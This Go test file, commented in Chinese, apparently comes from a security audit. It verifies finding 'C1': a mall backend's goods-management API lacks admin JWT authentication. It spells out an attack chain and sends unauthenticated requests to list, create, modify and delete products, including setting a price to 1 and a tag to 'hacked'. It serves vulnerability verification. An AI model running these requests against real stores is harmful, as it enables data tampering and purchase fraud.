package test

// C1: 商品管理接口完全无认证
// 运行: go test ./test/ -v -timeout 120s -count=1 -run TestC1
//
// 漏洞根因: router/manage/manage_goods_info.go 中商品路由组缺少 AdminJWTAuth() 中间件
// 对比正常实现: router/manage/manage_carousel.go 使用了 .Use(middleware.AdminJWTAuth())
//
// 攻击链:
//   1. 攻击者无 token, 直接访问 /manage-api/v1/goods/list -> 读取全部商品数据
//   2. 攻击者 POST /manage-api/v1/goods -> 创建恶意商品(可篡改价格/图片)
//   3. 攻击者 PUT /manage-api/v1/goods -> 修改已有商品(价格/库存/状态)
//   4. 攻击者 DELETE /manage-api/v1/deleteMallGoodsInfo -> 删除商品
//
// 影响: 商品数据完全失控, 攻击者可随意增删改查, 无需任何认证

import (
	"strings"
	"testing"
)

// TestC1_List 验证: 无 token 可读取商品列表
// 闭环: 无认证请求 -> 200 + 数据 -> 确认认证缺失
func TestC1_List(t *testing.T) {
	resp := doReq(t, "GET", "/manage-api/v1/goods/list", nil, "")
	r := parseResp(t, resp)

	if r.ResultCode == 200 {
		t.Logf("[C1 确认] 无需后台管理员登录, 直接通过管理接口获取商品列表")
		t.Logf("  源码: router/manage/manage_goods_info.go 路由组缺少 AdminJWTAuth()")
	} else {
		t.Errorf("[C1 未确认] 返回 %d: %s", r.ResultCode, r.Message)
	}
}

// TestC1_Create 验证: 无后台管理员登录可创建商品
// 闭环: 构造商品数据 -> 无 token POST -> 到达业务逻辑层(非认证拦截) -> 确认接口无认证
// 注: 即使业务层拒绝(分类ID无效), 只要不是认证拦截就证明接口缺少 AdminJWTAuth
func TestC1_Create(t *testing.T) {
	body := map[string]string{
		"goodsName":          "SECURITY_TEST_DELETE_ME",
		"goodsIntro":         "vuln test",
		"goodsCategoryId":    "46",
		"goodsCoverImg":      "/test.png",
		"goodsDetailContent": "test",
		"originalPrice":      "1",
		"sellingPrice":       "1",
		"stockNum":           "1",
		"tag":                "test",
		"goodsSellStatus":    "0",
	}
	resp := doReq(t, "POST", "/manage-api/v1/goods", body, "")
	r := parseResp(t, resp)

	if r.ResultCode == 200 && strings.Contains(r.Message, "成功") {
		t.Logf("[C1 确认] 无需后台管理员登录, 直接通过管理接口创建商品")
		t.Logf("  影响: 可创建钓鱼商品/篡改价格引流")
	} else if r.ResultCode == 500 && !strings.Contains(r.Message, "登录") && !strings.Contains(r.Message, "token") {
		// 业务层报错(如分类无效)而非认证拦截 -> 证明请求绕过了认证到达了业务逻辑
		t.Logf("[C1 确认] 无需后台管理员登录, 请求到达业务逻辑层(非认证拦截): %s", r.Message)
	} else {
		t.Errorf("[C1 未确认] 创建返回 %d: %s", r.ResultCode, r.Message)
	}
}

// TestC1_Update 验证: 无后台管理员登录可修改商品(价格/库存等关键字段)
// 闭环: 构造修改数据 -> 无 token PUT -> 到达业务逻辑层(非认证拦截) -> 确认接口无认证
func TestC1_Update(t *testing.T) {
	body := map[string]string{
		"goodsId":            "10902",
		"goodsName":          "SECURITY_TEST_MODIFIED",
		"goodsIntro":         "modified",
		"goodsCategoryId":    "46",
		"goodsCoverImg":      "/test.png",
		"goodsDetailContent": "test",
		"originalPrice":      "99999",
		"sellingPrice":       "1",
		"stockNum":           "99999",
		"tag":                "hacked",
		"goodsSellStatus":    "0",
	}
	resp := doReq(t, "PUT", "/manage-api/v1/goods", body, "")
	r := parseResp(t, resp)

	if r.ResultCode == 200 && strings.Contains(r.Message, "成功") {
		t.Logf("[C1 确认] 无需后台管理员登录, 直接通过管理接口修改商品(价格/库存)")
		t.Logf("  影响: 可将高价商品改为1元, 配合下单实现0元购")
	} else if r.ResultCode == 500 && !strings.Contains(r.Message, "登录") && !strings.Contains(r.Message, "token") {
		t.Logf("[C1 确认] 无需后台管理员登录, 请求到达业务逻辑层(非认证拦截): %s", r.Message)
	} else {
		t.Errorf("[C1 未确认] 修改返回 %d: %s", r.ResultCode, r.Message)
	}
}

// TestC1_Delete 验证: 无 token 可访问删除接口
// 闭环: 无 token DELETE -> HTTP 200 -> 确认接口无认证拦截
// 注: 即使ID不存在返回HTTP 200, 也说明接口层面无认证
func TestC1_Delete(t *testing.T) {
	body := map[string]interface{}{"goodsId": 99999}
	resp := doReq(t, "DELETE", "/manage-api/v1/deleteMallGoodsInfo", body, "")
	r := parseResp(t, resp)

	if resp.StatusCode == 200 {
		t.Logf("[C1 确认] 无需后台管理员登录, 直接通过管理接口删除商品")
		t.Logf("  响应: code=%d, msg=%s", r.ResultCode, r.Message)
	} else {
		t.Errorf("[C1 未确认] 删除返回 HTTP %d", resp.StatusCode)
	}
}
